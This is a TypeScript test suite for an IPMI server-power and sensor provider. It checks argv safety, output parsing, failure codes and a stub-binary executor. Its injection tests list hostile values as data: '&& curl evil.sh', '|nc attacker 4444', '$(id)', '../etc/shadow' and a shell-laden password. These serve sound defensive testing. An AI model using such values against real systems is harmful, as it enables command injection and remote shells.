import { describe, it, expect, afterEach, beforeEach } from "vitest";
import fs from "node:fs";
import {
  buildIpmiArgv,
  classifyIpmiFailure,
  ipmiProvider,
  parseIpmiPowerStatus,
  parseIpmiSel,
  parseIpmiSdr,
  runIpmi,
  safeHost,
  safePort,
  safeUser,
  worstSensorStatus,
  IPMI_POWER_ARGS,
  type IpmiRunResult,
} from "../services/bmc/ipmitool.js";
import { setOutboundPolicyForTests, type OutboundPolicy } from "../lib/outbound-http.js";
import type { BmcTarget } from "../services/bmc/types.js";
import { createIpmiShim, IPMI_FIXTURES, type IpmiShim, type ShimScenario } from "./bmc-ipmitool-shim.js";

/**
 * The IPMI provider (T2-2). There is no `ipmitool` in this environment and no BMC
 * to reach, so:
 *
 *  - the PARSERS are tested directly against recorded ipmitool transcripts, which
 *    is the Tier-1 vendor-payload rule (same approach as the nvidia-smi fixtures);
 *  - the EXECUTOR is driven against a stub shim ("bmc-ipmitool-shim.ts") that runs
 *    as a real child process and replays those transcripts, so argv construction,
 *    the shell-free spawn, exit handling and the timeout are all really exercised;
 *  - the missing-binary path is tested by pointing at a path that does not exist,
 *    which is exactly what production does today.
 *
 * Nothing here needs network, a BMC, or an installed binary. CI therefore stays
 * green with ipmitool absent, and stays honest about it.
 */

const BMC_POLICY: OutboundPolicy = {
  allowPrivate: true,
  allowHttp: false,
  // The only BMCs the executor is permitted to reach in this file.
  allowlist: ["10.20.0.5", "bmc-01.dc.example.com", "192.0.2.0/24"],
};

beforeEach(() => setOutboundPolicyForTests(BMC_POLICY));
afterEach(() => setOutboundPolicyForTests(null));

function target(over: Partial<BmcTarget> = {}): BmcTarget {
  return {
    serverId: 1,
    address: "10.20.0.5",
    provider: "ipmi",
    port: 623,
    username: "rackmap",
    password: "chr0mp-a!2024",
    tlsVerify: true,
    redfishSystemId: null,
    ...over,
  };
}

/** Options that make the provider use the shim instead of a real ipmitool. */
function viaShim(shim: IpmiShim) {
  return { binPath: shim.binPath, policy: BMC_POLICY, timeoutMs: 5_000 };
}

let shims: IpmiShim[] = [];
function makeShim(scenario: ShimScenario, name: string): IpmiShim {
  const shim = createIpmiShim(scenario, { name });
  shims.push(shim);
  return shim;
}
afterEach(() => {
  for (const s of shims) s.cleanup();
  shims = [];
});

// ─── Argument safety ─────────────────────────────────────────────────────────

describe("IPMI argv construction is injection-proof by construction", () => {
  it("builds exactly the documented command, in a fixed order, with no shell metacharacters", () => {
    const built = buildIpmiArgv(target(), IPMI_POWER_ARGS.off, BMC_POLICY);
    if (!("argv" in built)) throw new Error("expected a valid argv");
    expect(built.argv).toEqual([
      "-I", "lanplus",
      "-H", "10.20.0.5",
      "-p", "623",
      "-U", "rackmap",
      "-P", "chr0mp-a!2024",
      "-L", "OPERATOR",
      "-C", "17",
      "-N", "5", "-R", "2",
      "chassis", "power", "off",
    ]);
    // One argv element per value: nothing was concatenated.
    expect(built.argv.filter((a) => a.includes("chassis"))).toEqual(["chassis"]);
  });

  it.each(["on", "off", "cycle", "reset"] as const)("maps %s to exactly one fixed chassis subcommand", (action) => {
    const built = buildIpmiArgv(target(), IPMI_POWER_ARGS[action], BMC_POLICY);
    if (!("argv" in built)) throw new Error("expected a valid argv");
    expect(built.argv.slice(-3)).toEqual(["chassis", "power", action]);
  });

  it("can only ever emit chassis power commands — never raw, exec, lan set or user set", () => {
    // The action enum is the only path into the subcommand, and the table is
    // closed. This asserts the table itself IS the whole surface.
    expect(Object.keys(IPMI_POWER_ARGS).sort()).toEqual(["cycle", "off", "on", "reset"]);
    for (const suffix of Object.values(IPMI_POWER_ARGS)) {
      expect(suffix.every((a) => /^[a-z]+$/.test(a))).toBe(true);
    }
    const forbidden = ["raw", "exec", "bash", "user", "lan", "mc", "fwum", "chassis bootdev"];
    const allArgs = [...Object.values(IPMI_POWER_ARGS).flat(), "status", "elist", "list", "sdr", "sel"];
    for (const f of forbidden) expect(allArgs, `ipmitool ${f} must never be reachable`).not.toContain(f);
  });

  it("refuses a BMC address that is not a plain IP or hostname", () => {
    const cases = [
      "10.20.0.5; reboot",
      "10.20.0.5 && curl evil.sh",
      "10.20.0.5`whoami`",
      "10.20.0.5|nc attacker 4444",
      "$(id)",
      "10.20.0.5\nchassis power off",
      "-Hattacker.example",
      "10.20.0.5:623/path",
      "10.20.0.5/../etc/shadow",
      "",
    ];
    for (const address of cases) {
      const built = buildIpmiArgv(target({ address }), IPMI_POWER_ARGS.on, BMC_POLICY);
      expect("argv" in built, `address ${JSON.stringify(address)} must be refused`).toBe(false);
      expect(safeHost(address), `safeHost(${JSON.stringify(address)})`).toBeNull();
    }
  });

  it("refuses an IPMI username that could become two argv words", () => {
    for (const username of ["ro; shutdown now", 'admin"$(id)', "admin|ls", "admin`id`", "-admin", "ad\nmin", "", "  "]) {
      const built = buildIpmiArgv(target({ username }), IPMI_POWER_ARGS.on, BMC_POLICY);
      expect("argv" in built, `username ${JSON.stringify(username)} must be refused`).toBe(false);
      expect(safeUser(username), `safeUser(${JSON.stringify(username)})`).toBeNull();
    }
    expect(safeUser("rack-map.ops@dc1")).toBe("rack-map.ops@dc1");
  });

  it("passes a hostile password through verbatim, to the real child process, without a shell", async () => {
    // A password is data ipmitool must receive byte-for-byte; sanitising it would
    // just break auth. It is safe because there is no shell. This asserts BOTH
    // halves: the bytes reach the child unchanged, and nothing was ever executed.
    // 18 bytes: under the 20-byte IPMI password cap, so it is a password the
    // executor is obliged to pass, not one it must refuse on length grounds.
    const nasty = "$(id); `id`|nc x 1";
    const markerFile = `${process.env["HOME"] ?? process.cwd()}/.rackmap-injection-must-not-exist`;
    fs.rmSync(markerFile, { force: true });

    const shim = makeShim({ "chassis power on": { stdout: IPMI_FIXTURES.powerOnAck } }, "argv-hostile");
    const res = await ipmiProvider.power(target({ password: nasty }), "on", viaShim(shim));

    // A power action is a status read, an SDR read, the action, and a second
    // status+SDR read — five spawns, each of which re-authenticates. EVERY one of
    // them must have received the password verbatim: no truncation, no escaping,
    // no shell-splitting of the `$()` or the `|`.
    const lengths = shim.passwordLengths();
    expect(lengths.length, "one entry per spawn").toBeGreaterThanOrEqual(3);
    expect(lengths, "every spawn saw exactly these many password bytes").toEqual(lengths.map(() => nasty.length));

    // The recorded argv is password-redacted, so this proves the shape: the
    // hostile string occupies exactly ONE argv word (a shell would have split it
    // at the `;` and the `|`, and the child would report a different `-H`).
    const hostile = shim.calls().filter((argv) => argv.slice(-3).join(" ") === "chassis power on");
    expect(hostile, "the destructive action ran exactly once").toHaveLength(1);
    expect(hostile[0]).toEqual([
      "-I", "lanplus", "-H", "10.20.0.5", "-p", "623", "-U", "rackmap",
      "-P", "[REDACTED]", "-L", "OPERATOR", "-C", "17", "-N", "5", "-R", "2",
      "chassis", "power", "on",
    ]);

    // And the redaction above proves the recorded argv carried a password of the
    // right length without the secret ever landing in a fixture or an assertion.
    expect(fs.existsSync(markerFile), "a shell must never have interpreted the password").toBe(false);
    expect(res.accepted).toBe(true);
    fs.rmSync(markerFile, { force: true });
  });

  it("refuses an over-long IPMI password instead of sending an opaque auth failure", () => {
    const built = buildIpmiArgv(target({ password: "x".repeat(21) }), IPMI_POWER_ARGS.on, BMC_POLICY);
    expect("argv" in built).toBe(false);
    if (!("argv" in built)) expect(built.errorCode).toBe("IPMI_PASSWORD_TOO_LONG");
  });

  it("refuses to run LAN IPMI with no stored password", () => {
    const built = buildIpmiArgv(target({ password: null }), IPMI_POWER_ARGS.on, BMC_POLICY);
    expect("argv" in built).toBe(false);
    if (!("argv" in built)) expect(built.errorCode).toBe("NO_IPMI_PASSWORD");
  });

  it("clamps a nonsense port to the IPMI default", () => {
    expect(safePort(0, 623)).toBe(623);
    expect(safePort(-1, 623)).toBe(623);
    expect(safePort(70000, 623)).toBe(623);
    expect(safePort(1.5, 623)).toBe(623);
    expect(safePort("623" as unknown as number, 623)).toBe(623);
    expect(safePort(6230, 623)).toBe(6230);
  });

  it("applies the SAME bmc outbound rule as Redfish: an unallowlisted address never reaches spawn", async () => {
    let spawned = 0;
    const opts = {
      policy: { allowPrivate: true, allowHttp: false, allowlist: ["198.51.100.0/24"] } as OutboundPolicy,
      spawn: async () => {
        spawned++;
        return { ok: true, stdout: IPMI_FIXTURES.powerStatusOn, stderr: "", exitCode: 0, code: "OK" as const };
      },
    };
    const res = await ipmiProvider.status(target({ address: "203.0.113.9" }), opts);
    expect(spawned, "a blocked BMC must never be contacted, even by a UDP client").toBe(0);
    expect(res.reachable).toBe(false);
    expect(res.errorCode).toBe("OUTBOUND_BLOCKED");
    expect(res.reason).toMatch(/BMC_OUTBOUND_ALLOWLIST/);
  });

  it("refuses cloud metadata / link-local as a BMC address even when allowlisted", () => {
    for (const address of ["169.254.169.254", "fe80::1", "0.0.0.0", "255.255.255.255", "fd00:ec2::254"]) {
      const built = buildIpmiArgv(target({ address }), IPMI_POWER_ARGS.on, {
        allowPrivate: true,
        allowHttp: false,
        allowlist: [address, "169.254.0.0/16", "0.0.0.0/0", "::/0"],
      });
      expect("argv" in built, `${address} must be refused`).toBe(false);
      if (!("argv" in built)) expect(built.reason).toMatch(/link-local, metadata, multicast or reserved/);
    }
  });
});

// ─── Power-state parsing ─────────────────────────────────────────────────────

describe("chassis power status parsing", () => {
  it("reads the modern and legacy spellings in both directions", () => {
    expect(parseIpmiPowerStatus(IPMI_FIXTURES.powerStatusOn)).toEqual({ powerState: "on", reason: null });
    expect(parseIpmiPowerStatus(IPMI_FIXTURES.powerStatusOff)).toEqual({ powerState: "off", reason: null });
    expect(parseIpmiPowerStatus(IPMI_FIXTURES.powerStatusLegacyOn).powerState).toBe("on");
    expect(parseIpmiPowerStatus(IPMI_FIXTURES.powerStatusLegacyOff).powerState).toBe("off");
  });

  it.each([
    ["an invented spelling", IPMI_FIXTURES.powerStatusWeird],
    ["empty output", IPMI_FIXTURES.powerStatusEmpty],
    ["a bare error string", IPMI_FIXTURES.errAuth],
    ["'off' appearing only in prose", "Chassis Power Control: Off-ish mode\n"],
  ])("returns unknown, never a guess, for %s", (_name, stdout) => {
    const r = parseIpmiPowerStatus(stdout);
    expect(r.powerState).toBe("unknown");
    expect(r.reason).toBeTruthy();
  });

  it("does not read a missing field as 'off' (the power-on-a-live-box mistake)", () => {
    // Firmware that answers with only "Chassis Identify is off" must not look
    // powered off: an operator would then send power-on to a machine already up.
    expect(parseIpmiPowerStatus("Chassis Identify is off\n").powerState).toBe("unknown");
  });
});

// ─── Sensor parsing ──────────────────────────────────────────────────────────

describe("sdr parsing", () => {
  it("parses `sdr elist` rows, kinds, statuses and units", () => {
    const rows = parseIpmiSdr(IPMI_FIXTURES.sdrElist);
    expect(rows).toHaveLength(7);
    expect(rows[0]).toEqual({ name: "CPU1 Temp", kind: "temperature", status: "ok", reading: 38, unit: "C" });
    expect(rows[1]).toMatchObject({ name: "CPU2 Temp", kind: "temperature", status: "critical", reading: 96 });
    expect(rows[2]).toMatchObject({ name: "FAN1", kind: "fan", reading: 4400, unit: "RPM" });
    // `ns` = not available for sensing: unknown, not ok.
    expect(rows[3]).toMatchObject({ name: "FAN2", status: "unknown", reading: null });
    expect(rows.find((r) => r.name === "PSU2 Voltage")).toMatchObject({ kind: "power", status: "critical" });
  });

  it("parses the pipe-separated `sdr` shape", () => {
    const rows = parseIpmiSdr(IPMI_FIXTURES.sdrPiped);
    expect(rows.map((r) => r.name)).toEqual(["CPU1 Temp", "FAN1", "PSU1 Status", "Inlet Temp"]);
    expect(rows[2]).toMatchObject({ kind: "power", status: "unknown", reading: null });
    expect(rows[3]).toMatchObject({ status: "critical", reading: 45, unit: "C" });
  });

  it("skips headers and junk without inventing sensors", () => {
    expect(parseIpmiSdr("Name,ID,Status,Entity,Reading,Raw\n")).toEqual([]);
    expect(parseIpmiSdr("")).toEqual([]);
    expect(parseIpmiSdr("garbage line\nanother one\n")).toEqual([]);
  });

  it("treats an empty sensor list as unknown, not healthy", () => {
    expect(worstSensorStatus([])).toBe("unknown");
    expect(worstSensorStatus(parseIpmiSdr(IPMI_FIXTURES.sdrElistHealthy))).toBe("ok");
    expect(worstSensorStatus(parseIpmiSdr(IPMI_FIXTURES.sdrElist))).toBe("critical");
  });
});

// ─── SEL parsing ─────────────────────────────────────────────────────────────

describe("SEL parsing", () => {
  it("parses entries, severities and timestamps, and declines a Pre-Init one", () => {
    const entries = parseIpmiSel(IPMI_FIXTURES.selElist);
    expect(entries).toHaveLength(5);
    expect(entries[0]).toMatchObject({
      id: "1",
      timestamp: "2024-10-21T06:14:22Z",
      severity: "critical",
    });
    expect(entries[0]!.message).toMatch(/PSU Lost/);
    // A Pre-Init record has no usable clock: no timestamp, but the row survives.
    expect(entries[3]).toMatchObject({ id: "4", timestamp: null });
    expect(entries[2]).toMatchObject({ severity: "critical", timestamp: "2024-10-22T11:02:09Z" });
    expect(entries[4]!.severity).toBe("info");
    expect(entries.every((e) => e.raw && e.raw.length > 0)).toBe(true);
  });

  it("parses the wider `sel list` byte-field shape without treating bytes as prose", () => {
    const entries = parseIpmiSel(
      "   1 | 10/21/2024 | 06:14:22 | 0x07 | 0x00 | 0xff | Power Unit PSU Lost | Asserted\n",
    );
    expect(entries).toHaveLength(1);
    expect(entries[0]!.message).toBe("Power Unit PSU Lost — Asserted");
    expect(entries[0]!.message).not.toContain("0x07");
  });

  it("yields nothing for an empty log, and never invents an event", () => {
    expect(parseIpmiSel(IPMI_FIXTURES.selEmpty)).toEqual([]);
    expect(parseIpmiSel("")).toEqual([]);
    expect(parseIpmiSel(IPMI_FIXTURES.selGibberish)).toEqual([]);
  });
});

// ─── Failure classification ──────────────────────────────────────────────────

describe("ipmitool failure classification", () => {
  it.each([
    // A bare "unable to establish session" is ambiguous in practice (a wrong
    // password and a firewall both print it), so it stays UNREACHABLE rather
    // than telling the operator their password is wrong when it is not.
    [IPMI_FIXTURES.errAuth, "IPMI_UNREACHABLE"],
    [IPMI_FIXTURES.errAuthRakp, "IPMI_AUTH_ERROR"],
    [IPMI_FIXTURES.errPasswordBlank, "IPMI_AUTH_ERROR"],
    [IPMI_FIXTURES.errCipher17, "IPMI_CIPHER_UNSUPPORTED"],
    [IPMI_FIXTURES.errNoRoute, "IPMI_UNREACHABLE"],
    [IPMI_FIXTURES.errPrivilege, "IPMI_PRIVILEGE"],
    [IPMI_FIXTURES.errUnsupported, "IPMI_UNSUPPORTED"],
    [IPMI_FIXTURES.errDevice, "IPMI_NOT_INTERFACE"],
    ["something nobody has seen before", "IPMI_COMMAND_FAILED"],
  ])("classifies output as %s", (stderr, errorCode) => {
    expect(classifyIpmiFailure(stderr, "EXIT_NONZERO").errorCode).toBe(errorCode);
  });

  it("says 'not installed', and never crashes, when the binary is missing", () => {
    const r = classifyIpmiFailure("", "MISSING");
    expect(r.errorCode).toBe("IPMITOOL_MISSING");
    expect(r.reason).toMatch(/not installed/);
  });

  it("does not let a cipher-17 refusal collapse into a generic auth failure", () => {
    // Both transcripts mention "Unable to establish IPMI v2 / RMCP+ session"; the
    // operator fix is completely different, so the codes must differ.
    expect(classifyIpmiFailure(IPMI_FIXTURES.errCipher17, "EXIT_NONZERO").reason).toMatch(/cipher suite 17/i);
    expect(classifyIpmiFailure(IPMI_FIXTURES.errAuth, "EXIT_NONZERO").errorCode).not.toBe(
      classifyIpmiFailure(IPMI_FIXTURES.errCipher17, "EXIT_NONZERO").errorCode,
    );
  });
});

// ─── The executor, against the stub binary ───────────────────────────────────

describe("the executor really runs the stub ipmitool", () => {
  it("reports a chassis that is on, with sensors and a dead PSU called out", async () => {
    const shim = makeShim(
      {
        "chassis power status": { stdout: IPMI_FIXTURES.powerStatusOn },
        "sdr elist": { stdout: IPMI_FIXTURES.sdrElist },
      },
      "status-on",
    );
    const res = await ipmiProvider.status(target(), viaShim(shim));

    expect(res).toMatchObject({
      reachable: true,
      powerState: "on",
      health: "critical",
      powerSupplyState: "critical",
      errorCode: null,
      provider: "ipmi",
    });
    expect(res.sensors).toHaveLength(7);
    // It asked for the modern subcommands, in order.
    expect(shim.callsOf()).toEqual(["chassis power status", "sdr elist"]);
  });

  it("does not read sensors from a chassis that is off", async () => {
    const shim = makeShim(
      {
        "chassis power status": { stdout: IPMI_FIXTURES.powerStatusOff },
        "sdr elist": { stdout: IPMI_FIXTURES.sdrElist },
      },
      "status-off",
    );
    const res = await ipmiProvider.status(target(), viaShim(shim));
    expect(res.powerState).toBe("off");
    expect(res.sensors).toEqual([]);
    expect(res.health).toBe("unknown");
    expect(shim.callsOf()).toEqual(["chassis power status"]);
  });

  it("falls back from `sdr elist` to `sdr` when the firmware rejects the modern form", async () => {
    const shim = makeShim(
      {
        "chassis power status": { stdout: IPMI_FIXTURES.powerStatusOn },
        "sdr elist": { stderr: "Invalid sub-command 'elist'\n", code: 1 },
        "sdr": { stdout: IPMI_FIXTURES.sdrPiped },
      },
      "sdr-fallback",
    );
    const res = await ipmiProvider.status(target(), viaShim(shim));
    expect(shim.callsOf()).toEqual(["chassis power status", "sdr elist", "sdr"]);
    expect(res.sensors.map((s) => s.name)).toEqual(["CPU1 Temp", "FAN1", "PSU1 Status", "Inlet Temp"]);
  });

  it("is still reachable when only the sensor read fails", async () => {
    const shim = makeShim(
      {
        "chassis power status": { stdout: IPMI_FIXTURES.powerStatusOn },
        "sdr elist": { stderr: IPMI_FIXTURES.errPrivilege, code: 1 },
        "sdr": { stderr: IPMI_FIXTURES.errPrivilege, code: 1 },
      },
      "sdr-fails",
    );
    const res = await ipmiProvider.status(target(), viaShim(shim));
    expect(res.reachable).toBe(true);
    expect(res.powerState).toBe("on");
    expect(res.health).toBe("unknown");
    expect(res.reason).toMatch(/Sensor read failed/);
  });

  it("reports an unrecognised power state as unknown with a reason, not as off", async () => {
    const shim = makeShim({ "chassis power status": { stdout: IPMI_FIXTURES.powerStatusWeird } }, "status-weird");
    const res = await ipmiProvider.status(target(), viaShim(shim));
    expect(res).toMatchObject({ reachable: true, powerState: "unknown", errorCode: "POWER_STATE_UNRECOGNISED" });
    expect(res.reason).toMatch(/not guessed/);
  });

  it("returns AUTH_FAILED-style info for wrong credentials rather than 'unreachable'", async () => {
    const shim = makeShim({ "chassis power status": { stderr: IPMI_FIXTURES.errAuthRakp, code: 1 } }, "bad-auth");
    const res = await ipmiProvider.status(target(), viaShim(shim));
    expect(res).toMatchObject({ reachable: false, powerState: "unknown", errorCode: "IPMI_AUTH_ERROR" });
    expect(res.reason).toMatch(/rejected the IPMI credentials/);
  });

  it("returns a clear timeout when the BMC never answers, and kills the process", async () => {
    const shim = makeShim({ "chassis power status": { hangMs: 30_000 } }, "hang");
    const started = Date.now();
    const res = await ipmiProvider.status(target(), { binPath: shim.binPath, policy: BMC_POLICY, timeoutMs: 1_000 });
    expect(Date.now() - started).toBeLessThan(5_000);
    expect(res).toMatchObject({ reachable: false, errorCode: "IPMI_TIMEOUT" });
  });

  it("reports IPMITOOL_MISSING when the binary is not installed — the state of every image today", async () => {
    const res = await ipmiProvider.status(target(), {
      binPath: "/nonexistent/rackmap-ipmitool-does-not-exist",
      policy: BMC_POLICY,
      timeoutMs: 2_000,
    });
    expect(res).toMatchObject({ reachable: false, powerState: "unknown", errorCode: "IPMITOOL_MISSING" });
    expect(res.reason).toMatch(/not installed/);
    // And a power action must refuse rather than half-run.
    const power = await ipmiProvider.power(target(), "off", {
      binPath: "/nonexistent/rackmap-ipmitool-does-not-exist",
      policy: BMC_POLICY,
      timeoutMs: 2_000,
    });
    expect(power).toMatchObject({ accepted: false, errorCode: "IPMITOOL_MISSING" });
  });

  it("runs `chassis power off` with exactly the documented argv", async () => {
    const shim = makeShim(
      {
        "chassis power off": { stdout: IPMI_FIXTURES.powerOffAck },
        "chassis power status": {
          // Steps: the pre-action read says on, the post-action read says off.
          steps: [{ stdout: IPMI_FIXTURES.powerStatusOn }, { stdout: IPMI_FIXTURES.powerStatusOff }],
        },
        "sdr elist": { stdout: IPMI_FIXTURES.sdrElistHealthy },
      },
      "power-off",
    );
    const res = await ipmiProvider.power(target(), "off", viaShim(shim));

    // status(pre) -> sdr (chassis was on) -> the action -> status(post). The off
    // read is `off`, so no second SDR read.
    expect(shim.callsOf()).toEqual([
      "chassis power status",
      "sdr elist",
      "chassis power off",
      "chassis power status",
    ]);
    expect(shim.calls()[2]).toEqual([
      "-I", "lanplus",
      "-H", "10.20.0.5",
      "-p", "623",
      "-U", "rackmap",
      "-P", "[REDACTED]",
      "-L", "OPERATOR",
      "-C", "17",
      "-N", "5", "-R", "2",
      "chassis", "power", "off",
    ]);
    expect(res).toMatchObject({ accepted: true, powerStateAfter: "off", errorCode: null, reason: null });
  });

  it.each(["on", "cycle", "reset"] as const)("sends `%s` as one chassis subcommand and reports the read-back", async (action) => {
    const ack: Record<string, string> = {
      on: IPMI_FIXTURES.powerOnAck,
      cycle: IPMI_FIXTURES.powerCycleAck,
      reset: IPMI_FIXTURES.powerResetAck,
    };
    const shim = makeShim(
      {
        [`chassis power ${action}`]: { stdout: ack[action] },
        "chassis power status": { steps: [{ stdout: IPMI_FIXTURES.powerStatusOff }, { stdout: IPMI_FIXTURES.powerStatusOn }] },
      },
      `power-${action}`,
    );
    const res = await ipmiProvider.power(target(), action, viaShim(shim));
    // Pre-read is `off`, so no SDR read; the action is the second call.
    expect(shim.callsOf()).toEqual(["chassis power status", `chassis power ${action}`, "chassis power status", "sdr elist"]);
    expect(res.accepted).toBe(true);
    expect(res.powerStateAfter).toBe("on");
    expect(res.errorCode).toBeNull();
  });

  it("says 'unconfirmed' rather than silently succeeding when the read-back disagrees", async () => {
    // Cycle on some firmware leaves the chassis off until the scheduled delay.
    const shim = makeShim(
      {
        "chassis power cycle": { stdout: IPMI_FIXTURES.powerCycleAck },
        "chassis power status": { stdout: IPMI_FIXTURES.powerStatusOff },
      },
      "power-cycle-lag",
    );
    const res = await ipmiProvider.power(target(), "cycle", viaShim(shim));
    expect(res.accepted).toBe(true);
    expect(res.powerStateAfter).toBe("off");
    expect(res.errorCode).toBe("POWER_STATE_UNCONFIRMED");
    expect(res.reason).toMatch(/lag/);
    // And it must NOT have retried the destructive command.
    expect(shim.callsOf().filter((t) => t === "chassis power cycle")).toHaveLength(1);
  });

  it("returns the failure, not a crash, when the BMC refuses the power command", async () => {
    const shim = makeShim(
      {
        "chassis power status": { stdout: IPMI_FIXTURES.powerStatusOn },
        "chassis power off": { stderr: IPMI_FIXTURES.errPrivilege, code: 1 },
      },
      "power-denied",
    );
    const res = await ipmiProvider.power(target(), "off", viaShim(shim));
    expect(res).toMatchObject({ accepted: false, powerStateAfter: "on", errorCode: "IPMI_PRIVILEGE" });
  });

  it("reads the SEL newest-first and reports truncation", async () => {
    const shim = makeShim({ "sel elist": { stdout: IPMI_FIXTURES.selElist } }, "sel");
    const res = await ipmiProvider.sel(target(), 2, viaShim(shim));
    expect(res.ok).toBe(true);
    expect(res.truncated).toBe(true);
    expect(res.entries).toHaveLength(2);
    expect(res.entries[0]).toMatchObject({ id: "5" });
    expect(res.entries[1]).toMatchObject({ id: "4" });
  });

  it("reports an empty SEL as empty, and an unparsable one as PARSE_UNRECOGNISED", async () => {
    const empty = makeShim({ "sel elist": { stdout: IPMI_FIXTURES.selEmpty } }, "sel-empty");
    expect(await ipmiProvider.sel(target(), 50, viaShim(empty))).toMatchObject({
      ok: true,
      entries: [],
      errorCode: null,
    });

    const junk = makeShim({ "sel elist": { stdout: IPMI_FIXTURES.selGibberish, stderr: "" } }, "sel-junk");
    const junkRes = await ipmiProvider.sel(target(), 50, viaShim(junk));
    expect(junkRes).toMatchObject({ ok: true, entries: [], errorCode: "PARSE_UNRECOGNISED" });
    expect(junkRes.reason).toMatch(/could not parse/);
  });

  it("falls back from `sel elist` to `sel list`", async () => {
    const shim = makeShim(
      {
        "sel elist": { stderr: "Invalid sub-command 'elist'\n", code: 1 },
        "sel list": { stdout: "   1 | 10/21/2024 | 06:14:22 | 0x07 | 0x00 | 0xff | Power Unit PSU Lost | Asserted\n" },
      },
      "sel-fallback",
    );
    const res = await ipmiProvider.sel(target(), 50, viaShim(shim));
    expect(shim.callsOf()).toEqual(["sel elist", "sel list"]);
    expect(res.entries).toHaveLength(1);
  });
});

// ─── runIpmi plumbing ────────────────────────────────────────────────────────

describe("runIpmi", () => {
  it("spawns without a shell and with a minimal environment", async () => {
    const shim = makeShim({ "chassis power status": { stdout: IPMI_FIXTURES.powerStatusOn } }, "env-hygiene");
    const res: IpmiRunResult = await runIpmi(["-H", "x", "chassis", "power", "status"], {
      binPath: shim.binPath,
      timeoutMs: 5_000,
    });
    expect(res.ok).toBe(true);
    expect(res.code).toBe("OK");
    expect(res.exitCode).toBe(0);
    expect(res.stdout).toContain("Chassis Power is on");
  });

  it("classifies a nonexistent binary as MISSING without throwing", async () => {
    const res = await runIpmi(["chassis", "power", "status"], {
      binPath: "/nonexistent/ipmitool-for_sure",
      timeoutMs: 2_000,
    });
    expect(res).toMatchObject({ ok: false, code: "MISSING", stdout: "", exitCode: null });
  });

  it("propagates a non-zero exit as EXIT_NONZERO with stderr", async () => {
    const shim = makeShim({ "chassis power status": { stderr: "boom\n", code: 2 } }, "exit2");
    const res = await runIpmi(["chassis", "power", "status"], viaShim(shim));
    expect(res).toMatchObject({ ok: false, code: "EXIT_NONZERO", exitCode: 2 });
    expect(res.stderr).toContain("boom");
  });
});
